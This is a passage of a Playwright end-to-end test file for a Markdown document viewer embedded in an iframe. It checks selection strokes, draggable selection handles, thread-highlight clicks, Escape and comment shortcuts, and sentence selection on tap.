    const source = `${long}\n\n| Name | Value |\n|---|---|\n| alpha | a cell passage |\n`;
    await show(page, source);
    const f = await frame(page);
    await selectText(f, 'A passage', 'a cell');

    // Each line of the selected text, and the colours the passes are filled with.
    const drawn = () =>
      f.evaluate(() => {
        const range = document.getSelection()!.getRangeAt(0);
        const p = document.querySelector('#doc p')!;
        const lines = Array.from(range.getClientRects()).filter((r) => r.width > 0 && r.bottom <= p.getBoundingClientRect().bottom + 1);
        const colour = (token: string) => {
          const probe = document.body.appendChild(document.createElement('i'));
          probe.style.color = `var(${token})`;
          const c = getComputedStyle(probe).color;
          probe.remove();
          return c;
        };
        return {
          paragraphLines: new Set(lines.map((r) => Math.round(r.top))).size,
          colours: { marker: colour('--marker'), deep: colour('--marker-deep') },
        };
      });
    const d = await drawn();
    expect(d.paragraphLines).toBeGreaterThan(1);
    const passes = PASSES[colorScheme].thread.map((opacity, i) => ({
      fill: i === 0 ? d.colours.marker : d.colours.deep,
      opacity: expect.closeTo(opacity, 5),
      blend: PASSES[colorScheme].blend,
    }));
    await expect(async () => {
      const strokes = await selectionStrokes(f);
      // The paragraph's lines, then the four cells' (Name, Value, alpha, a cell), clipped to the table's
      // box as a thread's are.
      expect(strokes.map((s) => s.clipped)).toEqual([...Array<boolean>(d.paragraphLines).fill(false), true, true, true, true]);
      for (const s of strokes) expect(s.passes).toEqual(passes);
    }).toPass();

    // Under the strokes and the handles, the selected text looks as it does unselected: the browser's
    // colour is hidden.
    const paragraph = page.frameLocator('iframe.doc-frame').locator('#doc p').first();
    const layers = (visibility: string) =>
      f.evaluate((v) => {
        for (const l of document.querySelectorAll<HTMLElement>('.strokes, .handles')) l.style.setProperty('visibility', v);
      }, visibility);
    await layers('hidden');
    const selected = await paragraph.screenshot();
    await f.evaluate(() => document.getSelection()!.removeAllRanges());
    await expect.poll(async () => (await selectionStrokes(f)).length).toBe(0);
    expect((await paragraph.screenshot()).equals(selected)).toBe(true);
    await layers('');

    // The source view: a line of it.
    await sourceView(page);
    await selectText(f, 'alpha', 'alpha');
    await expect.poll(async () => (await selectionStrokes(f)).map((s) => s.passes)).toEqual([passes]);
  });
}

test('a selection’s strokes keep their paths as it grows or shrinks at either end, and change for a new selection', async ({ page }) => {
  await loadBundle(page, code);
  const words = Array.from({ length: 300 }, (_, i) => `w${i}`);
  await show(page, words.join(' '));
  const f = await frame(page);
  // Each line's paths, by where the line is.
  const byLine = async () => new Map((await selectionStrokes(f)).map((s) => [Math.round(s.box.top + 2), s.paths.join(' ')]));
  // Selects, and waits for a stroke on each line of the selection and none elsewhere.
  const after = async (anchor: string, focus: string) => {
    await selectText(f, anchor, focus);
    const lines = await f.evaluate(() => {
      const rects = Array.from(document.getSelection()!.getRangeAt(0).getClientRects()).filter((r) => r.width > 0);
      return [...new Set(rects.map((r) => Math.round(r.top)))].sort((a, b) => a - b);
    });
    await expect.poll(async () => [...(await byLine()).keys()].sort((a, b) => a - b)).toEqual(lines);
    return byLine();
  };
  const unselect = async () => {
    await f.evaluate(() => document.getSelection()!.removeAllRanges());
    await expect.poll(async () => (await byLine()).size).toBe(0);
  };
  // The lines both cover keep their paths.
  const keeps = (before: Map<number, string>, now: Map<number, string>) => {
    const shared = [...before.keys()].filter((top) => now.has(top));
    expect(shared.length).toBeGreaterThan(1);
    for (const top of shared) expect(now.get(top), `the line at ${top}`).toBe(before.get(top));
  };

  // Forwards: grows, then shrinks, at its focus.
  const forward = await after('w0 ', 'w120');
  const grown = await after('w0 ', 'w280');
  expect(grown.size).toBeGreaterThan(forward.size);
  keeps(forward, grown);
  keeps(forward, await after('w0 ', 'w60'));

  // A new selection of the same text draws from a new seed.
  await unselect();
  const again = await after('w0 ', 'w120');
  const first = [...forward.keys()][0];
  expect(again.get(first)).not.toBe(forward.get(first));

  // Backwards (from the start of w280 to the end of the other): lines count from the anchor's, so
  // growing towards the start renumbers none.
  await unselect();
  const back = await after('w280', 'w160');
  const backGrown = await after('w280', 'w10 ');
  expect(backGrown.size).toBeGreaterThan(back.size);
  keeps(back, backGrown);
  keeps(back, await after('w280', 'w200'));
});

test('a selection’s strokes follow a drag as it moves, and go when it collapses', async ({ page, isMobile }) => {
  test.skip(isMobile, 'a touch screen selects with the platform’s handles');
  await loadBundle(page, code);
  const words = Array.from({ length: 300 }, (_, i) => `w${i}`);
  await show(page, words.join(' '));
  const f = await frame(page);
  // The selection's report, which waits a moment after each change, never comes: the strokes are drawn
  // without it.
  await f.evaluate(() => (window.setTimeout = (() => 0) as unknown as typeof window.setTimeout));
  const start = await textAt(page, 'w0 ');
  await page.mouse.move(start.left + 1, start.y);
  await page.mouse.down();
  const lines = async () => (await selectionStrokes(f)).length;
  const to = await textAt(page, 'w100 ');
  await page.mouse.move(to.x, to.y, { steps: 5 });
  // Still pressed: the selection is being made.
  await expect.poll(lines).toBeGreaterThan(1);
  const some = await lines();
  const further = await textAt(page, 'w250 ');
  await page.mouse.move(further.x, further.y, { steps: 5 });
  await expect.poll(lines).toBeGreaterThan(some);
  await page.mouse.up();
  // A click elsewhere collapses it.
  await page.mouse.click(start.x, start.y);
  await expect.poll(lines).toBe(0);
});

test('a selection outlines the diagrams and images in it, and removed text in Show changes shows none', async ({ page }) => {
  await loadBundle(page, code);
  const source = `Before.\n\n\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n\n![dot](data:image/png;base64,${PNG.toString('base64')})\n\nAfter.\n`;
  const after = source.indexOf('After.');
  await show(page, source, [], [{ id: 'c1', start: after, end: after, removed: 'Gone, a removed paragraph.\n\n' }]);
  await firstDrawn(page);
  const f = await frame(page);
  await expect(page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg')).toBeVisible();
  await selectText(f, 'Before', 'After');
  const outlined = () =>
    f.evaluate(() => Array.from(document.querySelectorAll('[data-selected]'), (e) => ({ tag: e.tagName, outline: getComputedStyle(e).outlineStyle })));
  await expect.poll(outlined).toEqual([
    { tag: 'DIV', outline: 'solid' },
    { tag: 'IMG', outline: 'solid' },
  ]);
  expect(await f.evaluate(() => document.querySelector('[data-selected]')!.classList.contains('mermaid-diagram'))).toBe(true);

  // A stroke for "Before." and one for "After.", none over the removed paragraph between them.
  await expect.poll(async () => (await selectionStrokes(f)).length).toBe(2);
  const removed = await f.evaluate(() => {
    const r = document.querySelector('.shit-removed')!.getBoundingClientRect();
    return { top: r.top, bottom: r.bottom };
  });
  for (const s of await selectionStrokes(f)) expect(s.box.top + s.box.height <= removed.top + 2 || s.box.top >= removed.bottom - 2).toBe(true);

  await f.evaluate(() => document.getSelection()!.removeAllRanges());
  await expect.poll(outlined).toEqual([]);
});

test('the viewer can ask the frame to collapse its selection, whose strokes go', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Rollout\n\nWe enable the new checkout for **everyone** on Monday.\n';
  await show(page, source);
  const f = await frame(page);
  await page.evaluate(([s, e]) => window.docFrame.select(s, e), [source.indexOf('new checkout'), source.indexOf('** on')] as const);
  await expect.poll(async () => (await selectionStrokes(f)).length).toBe(1);
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('new checkout for **everyone');

  await page.evaluate(() => window.docFrame.collapse());
  await expect.poll(async () => (await selectionStrokes(f)).length).toBe(0);
  expect(await f.evaluate(() => document.getSelection()!.isCollapsed)).toBe(true);
  await expect.poll(async () => (await reported(page)).selections.at(-1)).toBeNull();
});

// The frame gets the keys while it has the focus, as it does once something in it was selected.
const focusFrame = (page: Page) => page.locator('iframe.doc-frame').focus();

test('Escape clears a selection in the doc, in both views, its strokes and handles going, and does nothing else', async ({ page, isMobile }) => {
  await loadBundle(page, code);
  const source = '# Rollout\n\nWe enable the new checkout for **everyone** on Monday.\n';
  await show(page, source);
  for (const view of ['rendered', 'source'] as const) {
    if (view === 'source') await sourceView(page);
    const f = await frame(page);
    await focusFrame(page);
    await selectText(f, 'new checkout', 'Monday');
    await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('new checkout for **everyone** on Monday');
    await expect.poll(async () => (await selectionStrokes(f)).length).toBeGreaterThan(0);
    if (!isMobile) await expect(handle(page, 'end')).toBeVisible();
    const escapes = (await reported(page)).escapes;

    await page.keyboard.press('Escape');
    await expect.poll(async () => (await reported(page)).selections.at(-1)).toBeNull();
    await expect.poll(async () => (await selectionStrokes(f)).length).toBe(0);
    await expect(handle(page, 'start')).toHaveCount(0);
    await expect(handle(page, 'end')).toHaveCount(0);
    // Reports come in order: the first Escape reached the viewer if this one counts twice.
    await page.keyboard.press('Escape');
    await expect.poll(async () => (await reported(page)).escapes).toBe(escapes + 1);
  }
});

test('Escape clears a selection in a block shown full screen before it leaves full screen', async ({ page, isMobile }) => {
  await loadBundle(page, code);
  // Tall enough for its controls.
  const rows = Array.from({ length: 40 }, (_, i) => `| row ${i} | value ${i} |`).join('\n');
  const doc = await show(page, `Before.\n\n| a | b |\n|---|---|\n| cell one | cell two |\n${rows}\n`);
  const f = await frame(page);
  await doc.getByRole('button', { name: 'Full screen' })[isMobile ? 'tap' : 'click']();
  const iframe = page.locator('iframe.doc-frame');
  await expect(iframe).toHaveClass(/fullscreen/);
  await selectText(f, 'one', 'cell two');
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('one | cell two');

  await page.keyboard.press('Escape');
  await expect.poll(async () => (await reported(page)).selections.at(-1)).toBeNull();
  await expect(iframe).toHaveClass(/fullscreen/);
  await page.keyboard.press('Escape');
  await expect(iframe).not.toHaveClass(/fullscreen/);
  await page.keyboard.press('Escape');
  await expect.poll(async () => (await reported(page)).escapes).toBe(1);
});

for (const mac of [false, true]) {
  test(`${mac ? 'Cmd+Option+M on a Mac' : 'Ctrl+Alt+M'} on a selection in the doc asks the viewer to comment on it, once it's reported; other keys and no selection don't`, async ({
    page,
  }) => {
    if (mac) await page.addInitScript(() => Object.defineProperty(Navigator.prototype, 'platform', { get: () => 'MacIntel' }));
    await loadBundle(page, code);
    const source = '# Rollout\n\nWe enable the new checkout for **everyone** on Monday.\n';
    await show(page, source);
    const f = await frame(page);
    await focusFrame(page);
    const [shortcut, other] = mac ? ['Meta+Alt+KeyM', 'Control+Alt+KeyM'] : ['Control+Alt+KeyM', 'Meta+Alt+KeyM'];
    await page.keyboard.press(shortcut);

    // The selection's report, which waits a moment after each change, never comes on its own.
    await f.evaluate(() => (window.setTimeout = (() => 0) as unknown as typeof window.setTimeout));
    await selectText(f, 'new checkout', 'everyone');
    for (const key of [other, 'Control+Shift+Alt+KeyM', 'Alt+KeyM', mac ? 'Meta+Control+Alt+KeyM' : 'Control+KeyM']) await page.keyboard.press(key);
    // Another selection, so a comment those keys asked for would be about the first.
    await selectText(f, 'Monday', 'Monday');
    await page.keyboard.press(shortcut);
    // Reports come in order: once the shortcut's comment is in, any asked for before it is too.
    const about = async () => {
      const { selections, comments } = await reported(page);
      return comments.map((n) => selections[n - 1]?.quote);
    };
    await expect.poll(async () => (await about()).at(-1)).toBe('Monday');
    expect(await about()).toEqual(['Monday']);
  });
}

// Where text of the doc is on the page.
async function textAt(page: Page, text: string) {
  const frame = (await page.locator('iframe.doc-frame').boundingBox())!;
  const r = await page.frameLocator('iframe.doc-frame').locator('body').evaluate((_, s) => {
    const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
    for (let n = walker.nextNode(); n; n = walker.nextNode()) {
      const i = n.textContent!.indexOf(s);
      if (i < 0) continue;
      const range = document.createRange();
      range.setStart(n, i);
      range.setEnd(n, i + s.length);
      const b = range.getBoundingClientRect();
      return { x: b.left + b.width / 2, y: b.top + b.height / 2, left: b.left, right: b.right };
    }
    throw new Error(`no ${s} in the doc`);
  }, text);
  return { x: frame.x + r.x, y: frame.y + r.y, left: frame.x + r.left, right: frame.x + r.right };
}

// The selection's handle at its start or end on the page, if it shows.
const handle = (page: Page, side: 'start' | 'end') => page.frameLocator('iframe.doc-frame').locator(`.handle.${side}:visible`);

// Drags a handle by its bar to the point a fraction of the way across text.
async function dragHandle(page: Page, side: 'start' | 'end', text: string, across: number, release = true) {
  const box = (await handle(page, side).boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.mouse.down();
  const to = await textAt(page, text);
  await page.mouse.move(to.left + (to.right - to.left) * across, to.y, { steps: 5 });
  if (release) await page.mouse.up();
}

test('a selection has a handle at each end with a mouse or trackpad, none while collapsed, being made by a drag, or on a touch screen', async ({
  page,
  isMobile,
}) => {
  await loadBundle(page, code);
  await show(page, 'We enable the new checkout for everyone on Monday.');
  const f = await frame(page);
  await selectText(f, 'new', 'everyone');
  await expect.poll(async () => (await selectionStrokes(f)).length).toBe(1);
  if (isMobile) {
    await expect(page.frameLocator('iframe.doc-frame').locator('.handle:visible')).toHaveCount(0);
    return;
  }

  // Each at its end's edge, the knob outside the line, the box wide and tall enough to grab.
  const start = (await handle(page, 'start').boundingBox())!;
  const end = (await handle(page, 'end').boundingBox())!;
  const [from, to] = [await textAt(page, 'new'), await textAt(page, 'everyone')];
  expect(start.x + start.width / 2).toBeCloseTo(from.left, 0);
  expect(end.x + end.width / 2).toBeCloseTo(to.right, 0);
  expect(start.y).toBeLessThan(end.y);
  for (const b of [start, end]) expect(Math.min(b.width, b.height)).toBeGreaterThanOrEqual(24);

  // While a drag makes a new one, away from the handles, none.
  const we = await textAt(page, 'We');
  await page.mouse.move(we.left + 1, we.y);
  await page.mouse.down();
  await page.mouse.move(to.x, to.y, { steps: 5 });
  await expect(page.frameLocator('iframe.doc-frame').locator('.handle:visible')).toHaveCount(0);
  await page.mouse.up();
  await expect(handle(page, 'end')).toBeVisible();

  await f.evaluate(() => document.getSelection()!.removeAllRanges());
  await expect(page.frameLocator('iframe.doc-frame').locator('.handle:visible')).toHaveCount(0);
});

test('dragging a handle moves its end alone, by words, past the other end too, and the strokes and Comment follow at once', async ({ page, isMobile }) => {
  test.skip(isMobile, 'a touch screen has the platform’s handles');
  await loadBundle(page, code);
  const source = 'alpha bravo charlie delta echo foxtrot golf hotel india juliett';
  // A thread's passage under the whole text, which no press of a handle opens.
  await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: 0, end: source.length, opens: true }]);
  const f = await frame(page);
  const last = async () => (await reported(page)).selections.at(-1);
  await selectText(f, 'delta', 'foxtrot');
  await expect.poll(async () => (await last())?.quote).toBe('delta echo foxtrot');

  // A click on a handle changes nothing.
  const box = (await handle(page, 'end').boundingBox())!;
  await page.mouse.click(box.x + box.width / 2, box.y + box.height / 2);
  expect(await f.evaluate(() => document.getSelection()!.toString())).toBe('delta echo foxtrot');
  expect((await reported(page)).highlightClicks).toEqual([]);
  // From here the selection's report, which waits a moment after each change, never comes on its own.
  await f.evaluate(() => (window.setTimeout = (() => 0) as unknown as typeof window.setTimeout));

  // Three quarters into hotel: its end. Still pressed, the report and the strokes have followed.
  await dragHandle(page, 'end', 'hotel', 0.75, false);
  await expect.poll(async () => (await last())?.quote).toBe('delta echo foxtrot golf hotel');
  const hotel = await textAt(page, 'hotel');
  const [frameBox, column] = [(await page.locator('iframe.doc-frame').boundingBox())!, await columnBox(page)];
  expect(column.x + (await last())!.focus.left).toBeCloseTo(hotel.right, 0);
  await expect.poll(async () => (await selectionStrokes(f)).at(-1)!.box.left + (await selectionStrokes(f)).at(-1)!.box.width).toBeGreaterThan(hotel.right - frameBox.x);
  await page.mouse.up();
  // No click on a highlight or new selection came from it.
  expect(await f.evaluate(() => document.getSelection()!.toString())).toBe('delta echo foxtrot golf hotel');
  expect((await reported(page)).highlightClicks).toEqual([]);

  // A quarter into bravo: its start.
  await dragHandle(page, 'start', 'bravo', 0.25);
  await expect.poll(async () => (await last())?.quote).toBe('bravo charlie delta echo foxtrot golf hotel');

  // The end, past the start to a quarter into alpha: the start stays as the other end, and the dragged
  // handle is the start now.
  await dragHandle(page, 'end', 'alpha', 0.25);
  await expect.poll(async () => (await last())?.quote).toBe('alpha ');
  expect(column.x + (await last())!.focus.left).toBeCloseTo((await textAt(page, 'alpha')).left, 0);
  const start = (await handle(page, 'start').boundingBox())!;
  expect(start.x + start.width / 2).toBeCloseTo((await textAt(page, 'alpha')).left, 0);

  // One short word on, where the pointer stays over the handle itself.
  await show(page, 'x y z w');
  await page.evaluate(() => window.docFrame.select(0, 3));
  await expect.poll(async () => (await last())?.quote).toBe('x y');
  await dragHandle(page, 'end', 'z', 0.9);
  await expect.poll(async () => (await last())?.quote).toBe('x y z');
});

test('a handle over the source view’s line numbers moves its end to that line’s start', async ({ page, isMobile }) => {
  test.skip(isMobile, 'a touch screen has the platform’s handles');
  await loadBundle(page, code);
  // A line that wraps, with the selection on a row of it after the first.
  const line = `${'We keep the sessions of every user somewhere. '.repeat(8)}Then in **Redis** for speed.`;
  await show(page, `# Plan\n\n${line}\n`, [], [], 'source');
  const f = await frame(page);
  await selectText(f, 'Then', 'Redis');
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('Then in **Redis');
  const box = (await handle(page, 'start').boundingBox())!;
  const row = (await page.frameLocator('iframe.doc-frame').locator('.source-line').nth(2).boundingBox())!;
  expect(box.y + box.height / 2).toBeGreaterThan((await textAt(page, 'We keep')).y + 5);
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.mouse.down();
  await page.mouse.move(row.x + 2, box.y + box.height / 2, { steps: 5 });
  await page.mouse.up();
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe(line.slice(0, line.indexOf('Redis') + 5));
});

test('a handle in a scrolling block moves with its scroll and is clipped to it', async ({ page, isMobile }) => {
  test.skip(isMobile, 'a touch screen has the platform’s handles');
  await loadBundle(page, code);
  const words = Array.from({ length: 60 }, (_, i) => `c${i}`).join(' ');
  await show(page, `\`\`\`\n${words}\n\`\`\`\n`);
  const f = await frame(page);
  // Room left of the block, where a handle scrolled out of it would show.
  await f.evaluate(() => (document.querySelector('pre')!.style.marginLeft = '200px'));
  await selectText(f, 'c2 ', 'c5');
  const frameBox = (await page.locator('iframe.doc-frame').boundingBox())!;
  const pre = (await page.frameLocator('iframe.doc-frame').locator('pre').boundingBox())!;
  const end = async () => {
    const b = (await page.frameLocator('iframe.doc-frame').locator('.handle.end').boundingBox())!;
    return { x: b.x + b.width / 2, y: b.y + b.height / 2 };
  };
  // Whether the point of the page is on a handle.
  const grabbable = (x: number, y: number) => f.evaluate(([x, y]) => !!document.elementFromPoint(x, y)?.classList.contains('handle'), [x - frameBox.x, y - frameBox.y]);
  const scroll = (left: number) => f.evaluate((x) => (document.querySelector('pre')!.scrollLeft = x), left);
  await expect(handle(page, 'end')).toBeVisible();
  const before = await end();
  await scroll(20);
  await expect.poll(async () => (await end()).x).toBeCloseTo(before.x - 20, 0);
  expect(await grabbable(before.x - 20, before.y)).toBe(true);

  // Scrolled 10px out of the block's view, it moves there too, but shows nowhere and can't be grabbed.
  await scroll(before.x - pre.x + 10);
  await expect.poll(async () => (await end()).x).toBeCloseTo(pre.x - 10, 0);
  expect(await grabbable(pre.x - 10, before.y)).toBe(false);
});

test('a single click or tap on a thread highlight reports the shortest one there, not a selection, a double click, a link or a control', async ({
  page,
  isMobile,
}) => {
  await loadBundle(page, code);
  const source = 'Outer text with an inner passage and [a link](x.md) inside.\n\n```mermaid\ngraph TD; A-->B\n```\n\nAfter.\n';
  const inner = source.indexOf('inner passage');
  const doc = await show(page, source, [
    { id: 't1', seed: '1', kind: 'thread', start: 0, end: source.indexOf('\n\n'), opens: true },
    { id: 't2', seed: '2', kind: 'open', start: inner, end: inner + 13, opens: true },
    // As short as t2, but after it.
    { id: 't3', seed: '3', kind: 'thread', start: inner, end: inner + 13, opens: true },
    // Shorter, but not painted, still sending or the draft.
    { id: 't4', seed: '4', kind: 'resolved', start: 0, end: 5, opens: true },
    { id: 's1', seed: 's1', kind: 'thread', start: inner, end: inner + 5 },
    { id: 'draft', seed: 'draft', kind: 'draft', start: inner + 6, end: inner + 13 },
    // Around the diagram, its controls included.
    { id: 't5', seed: '5', kind: 'thread', start: source.indexOf('inside.'), end: source.length - 1, opens: true },
  ]);
  await firstDrawn(page);
  await frame(page);
  await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
  const tap = async ({ x, y }: { x: number; y: number }) => (isMobile ? page.touchscreen.tap(x, y) : page.mouse.click(x, y));
  const press = async (text: string) => tap(await textAt(page, text));
  const clicks = async () => (await reported(page)).highlightClicks;

  await press('Outer');
  await press('inner');
  await press('passage');
  const svg = (await doc.locator('.mermaid-diagram svg').boundingBox())!;
  await tap({ x: svg.x + svg.width / 2, y: svg.y + svg.height / 2 });
  await expect.poll(clicks).toEqual(['t1', 't2', 't2', 't5']);

  // Reports come in order, so the click after an action that reports nothing shows it reported nothing.
  // A mouse click on a phone too: a tap right after a mouse click would count as its second.
  const nothingFrom = async (action: () => Promise<unknown>) => {
    const before = await clicks();
    await action();
    const { x, y } = await textAt(page, 'inner');
    await page.mouse.click(x, y);
    await expect.poll(clicks).toEqual([...before, 't2']);
  };
  // A double click's first click is a single click; its second isn't.
  const outer = await textAt(page, 'Outer');
  await page.mouse.dblclick(outer.x, outer.y);
  await press('inner');
  await expect.poll(clicks).toEqual(['t1', 't2', 't2', 't5', 't1', 't2']);
  // Also one whose second click selects nothing, which Chrome's never does: it selects the nearest word.
  const center = { x: svg.x + svg.width / 2, y: svg.y + svg.height / 2 };
  await page.mouse.click(center.x, center.y);
  const inFrame = (await page.locator('iframe.doc-frame').boundingBox())!;
  await (await frame(page))
    .locator('.mermaid-diagram svg')
    .dispatchEvent('click', { detail: 2, clientX: center.x - inFrame.x, clientY: center.y - inFrame.y });
  const innerAt = await textAt(page, 'inner');
  await page.mouse.click(innerAt.x, innerAt.y);
  await expect.poll(clicks).toEqual(['t1', 't2', 't2', 't5', 't1', 't2', 't5', 't2']);
  await nothingFrom(async () => {
    const [from, to] = [await textAt(page, 'Outer'), await textAt(page, 'with')];
    await page.mouse.move(from.left + 1, from.y);
    await page.mouse.down();
    await page.mouse.move(to.right - 1, to.y, { steps: 5 });
    await page.mouse.up();
  });
  // A selection extended by a click that doesn't move.
  const before = (await clicks()).length;
  await page.mouse.click(outer.x, outer.y);
  await expect.poll(async () => (await clicks()).length).toBe(before + 1);
  await nothingFrom(async () => {
    const { x, y } = await textAt(page, 'passage');
    await page.keyboard.down('Shift');
    await page.mouse.click(x, y);
    await page.keyboard.up('Shift');
  });
  await nothingFrom(async () => {
    await press('a link');
    await expect.poll(async () => (await reported(page)).links).toEqual(['x.md']);
  });
  const control = (name: string) => doc.getByRole('button', { name })[isMobile ? 'tap' : 'click']();
  await nothingFrom(async () => {
    await control('Full screen');
    await control('Close full screen');
  });
  if (isMobile) return;
  // Dragging pans a diagram zoomed past its box, without selecting.
  await nothingFrom(async () => {
    await control('Fit to width');
    await control('Zoom in');
    const box = (await doc.locator('.diagram-view').boundingBox())!;
    await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
    await page.mouse.down();
    await page.mouse.move(box.x + box.width / 2 - 60, box.y + box.height / 2 - 20, { steps: 5 });
    await page.mouse.up();
  });
});

test('a click or tap on a block shown full screen reports no highlight from under it', async ({ page, isMobile }) => {
  await loadBundle(page, code);
  const source = `${'A highlighted paragraph.\n\n'.repeat(12)}\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n`;
  const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: 0, end: source.indexOf('```'), opens: true }]);
  await firstDrawn(page);
  await frame(page);
  await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
  const tap = async ({ x, y }: { x: number; y: number }) => (isMobile ? page.touchscreen.tap(x, y) : page.mouse.click(x, y));
  const control = (name: string) => doc.getByRole('button', { name })[isMobile ? 'tap' : 'click']();

  await control('Full screen');
  const view = (await doc.locator('.fullscreen .diagram-view').boundingBox())!;
  await tap({ x: view.x + 60, y: view.y + view.height / 2 });
  await control('Close full screen');
  // Reports come in order, so this click's alone shows the one before reported nothing.
  await tap(await textAt(page, 'highlighted'));
  await expect.poll(async () => (await reported(page)).highlightClicks).toEqual(['t1']);
});

test('a single click or tap on the doc away from a highlight reports a doc click, not one on a highlight, a selection, a link, a control or a block shown full screen, nor one letting go of a selection or a long press', async ({
  page,
  isMobile,
}) => {
  await loadBundle(page, code);
  const source = 'Plain words, a highlighted passage and [a link](x.md) here.\n\n```mermaid\ngraph TD; A-->B\n```\n';
  const passage = source.indexOf('highlighted passage');
  const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: passage, end: passage + 19, opens: true }]);
  await firstDrawn(page);
  await frame(page);
  await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
  const tap = async ({ x, y }: { x: number; y: number }) => (isMobile ? page.touchscreen.tap(x, y) : page.mouse.click(x, y));
  const docClicks = async () => (await reported(page)).docClicks;
  const control = (name: string) => doc.getByRole('button', { name })[isMobile ? 'tap' : 'click']();
  // Reports come in order, so the highlight tap after an action shows the action reported no doc click.
  const nothingFrom = async (action: () => Promise<unknown>) => {
    const [clicks, docs] = [(await reported(page)).highlightClicks.length, await docClicks()];
    await action();
    await tap(await textAt(page, 'highlighted'));
    await expect.poll(async () => (await reported(page)).highlightClicks.length).toBe(clicks + 1);
    expect(await docClicks()).toBe(docs);
  };

  await tap(await textAt(page, 'Plain'));
  await expect.poll(docClicks).toBe(1);

  await nothingFrom(async () => {
    const [from, to] = [await textAt(page, 'Plain'), await textAt(page, 'words')];
    await page.mouse.move(from.left + 1, from.y);
    await page.mouse.down();
    await page.mouse.move(to.right - 1, to.y, { steps: 5 });
    await page.mouse.up();
  });
  await nothingFrom(async () => {
    await tap(await textAt(page, 'a link'));
    await expect.poll(async () => (await reported(page)).links).toEqual(['x.md']);
  });
  await nothingFrom(async () => {
    await control('Full screen');
    const view = (await doc.locator('.fullscreen .diagram-view').boundingBox())!;
    await tap({ x: view.x + 60, y: view.y + view.height / 2 });
    await control('Close full screen');
  });
  // One that lets go of a selection, made as a long press makes it.
  await nothingFrom(async () => {
    await (await frame(page)).evaluate(() => {
      const n = document.querySelector('#doc p')!.firstChild!;
      document.dispatchEvent(new PointerEvent('pointerdown', { pointerType: 'touch' }));
      document.getSelection()!.setBaseAndExtent(n, 0, n, 5);
      document.dispatchEvent(new PointerEvent('pointerup', { pointerType: 'touch' }));
    });
    await tap(await textAt(page, 'words'));
  });
  if (!isMobile) return;
  // A long press, which emulation follows with a click.
  await nothingFrom(async () => {
    const { x, y } = await textAt(page, 'words');
    const cdp = await page.context().newCDPSession(page);
    const at = Date.now() / 1000;
    await cdp.send('Input.dispatchTouchEvent', { type: 'touchStart', touchPoints: [{ x, y }], timestamp: at });
    await cdp.send('Input.dispatchTouchEvent', { type: 'touchEnd', touchPoints: [], timestamp: at + 0.5 });
  });
});

// A doc for the tests of a tap selecting its sentence, shown with a thread on "speed", which asks the
// frame to leave selected what selects says. search makes the browser select the word tapped after the
// click, as Chrome on Android's Touch to Search does.
async function tapDoc(page: Page, isMobile: boolean, { search = false, selects = 'sentence' as TapSelects } = {}) {
  await loadBundle(page, code);
  const source = [
    'Intro words. We keep sessions, e.g. in Redis, for speed! A [link](x.md) here.',
    '- First item. Second item here.',
    '```\ncode. more\n```',
    '## Plan ahead. Then go',
    '| Cell one. Cell two |\n| --- |\n| Row text. More row |',
    '- Outer item. Outer end\n  - Inner item. Inner end',
  ].join('\n\n');
  const speed = source.indexOf('speed');
  await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: speed, end: speed + 5, opens: true }]);
  const f = await frame(page);
  await page.evaluate((s) => window.docFrame.tapSelects(s), selects);
  await f.evaluate((on) => {
    document.addEventListener('click', (e) =>
      setTimeout(() => {
        if (!on) return;
        const r = document.caretRangeFromPoint(e.clientX, e.clientY)!;
        const t = r.startContainer.textContent!;
        let [s, end] = [r.startOffset, r.startOffset];
        while (s > 0 && /\w/.test(t[s - 1])) s--;
        while (end < t.length && /\w/.test(t[end])) end++;
        document.getSelection()!.setBaseAndExtent(r.startContainer, s, r.startContainer, end);
        (window as unknown as { searched: number }).searched++;
      }),
    );
  }, search);
  await f.evaluate(() => ((window as unknown as { searched: number }).searched = 0));
  return {
    f,
    tap: async (text: string) => {
      const { x, y } = await textAt(page, text);
      return isMobile ? page.touchscreen.tap(x, y) : page.mouse.click(x, y);
    },
    selection: () => f.evaluate(() => document.getSelection()!.toString()),
    // How many times the browser selected the word tapped.
    searched: () => f.evaluate(() => (window as unknown as { searched: number }).searched),
    quote: async () => (await reported(page)).selections.at(-1)?.quote,
    docClicks: async () => (await reported(page)).docClicks,
  };
}

test('on a phone, a tap on the doc selects the sentence it falls in and reports it, even once the browser selects the word', async ({ page, isMobile }) => {
  test.skip(!isMobile, 'a desktop’s clicks select nothing, as the tests below show');
  const { tap, selection, searched, quote } = await tapDoc(page, isMobile, { search: true });
  await tap('Redis');
  await expect.poll(searched).toBe(1);
  await expect.poll(selection).toBe('We keep sessions, e.g. in Redis, for speed!');
  await expect.poll(quote).toBe('We keep sessions, e.g. in Redis, for speed!');
});

// A list item's own text leaves out its nested list's.
for (const [block, word, sentence] of [
  ['a list item', 'Second', 'Second item here.'],
  ['a list item with a nested list', 'Outer end', 'Outer end'],
  ['a heading', 'Then', 'Then go'],
  ['a table’s header cell', 'Cell two', 'Cell two'],
  ['a table cell', 'More', 'More row'],
] as const) {
  test(`on a phone, a tap on ${block} selects its sentence`, async ({ page, isMobile }) => {
    test.skip(!isMobile, 'a desktop’s clicks select nothing, as the tests below show');
    const { tap, selection } = await tapDoc(page, isMobile);
    await tap(word);
    await expect.poll(selection).toBe(sentence);
  });
}

test('a tap on a code block selects it whole, even once the browser selects the word; a click on a desktop selects nothing', async ({ page, isMobile }) => {
